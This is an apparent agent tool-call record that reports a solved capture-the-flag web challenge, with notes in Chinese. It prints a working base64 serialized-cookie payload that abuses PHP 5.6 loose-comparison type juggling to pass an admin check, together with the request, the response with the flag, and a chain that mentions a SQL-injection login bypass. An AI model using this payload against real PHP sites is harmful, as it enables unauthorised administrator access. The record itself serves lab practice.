# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## Flag 获取成功 - PHP 5.6 类型混淆绕过 admin 检查\n\n**Flag**: `flag{f42b6ccb-617d-4aad-b3ea-f96f1d1c85a3}`\n\n**成功 Payload**: creds cookie 值 = `YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtpOjA7fQ==`\n\n**解码后序列化内容**: `a:2:{s:8:\"username\";s:5:\"admin\";s:8:\"password\";i:0;}`\n\n**利用原理**: PHP 5.6 类型混淆（Type Juggling）。服务端 admin 检查逻辑中密码比较使用 `==`（松散比较），当 password 字段为整数 0 时，`0 == \"非数字字符串\"` 在 PHP 5.6 中返回 TRUE（字符串被隐式转换为整数 0）。\n\n**请求**: GET /index.php, Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtpOjA7fQ==\n\n**响应**: HTTP 200, 页面显示 `Welcome Admin` + `Congratulations, here is the flag: flag{f42b6ccb-617d-4aad-b3ea-f96f1d1c85a3}`\n\n**完整绕过链路**:\n1. POST /index.php username=admin\u0026password=test → 302 + Set-Cookie: creds（SQL注入绕过第一层登录检查）\n2. 构造 creds cookie 将 password 字段类型改为整数 0 → GET /index.php 携带该 cookie → 第二层 admin 检查因 PHP 5.6 `==` 类型混淆被绕过 → 获取 flag","identifier":"flag_found_type_juggling","next_movements":[{"id":"try_serialize_admin_field","op":"done"},{"id":"try_sqli_in_cookie_value","op":"done"}]}
```

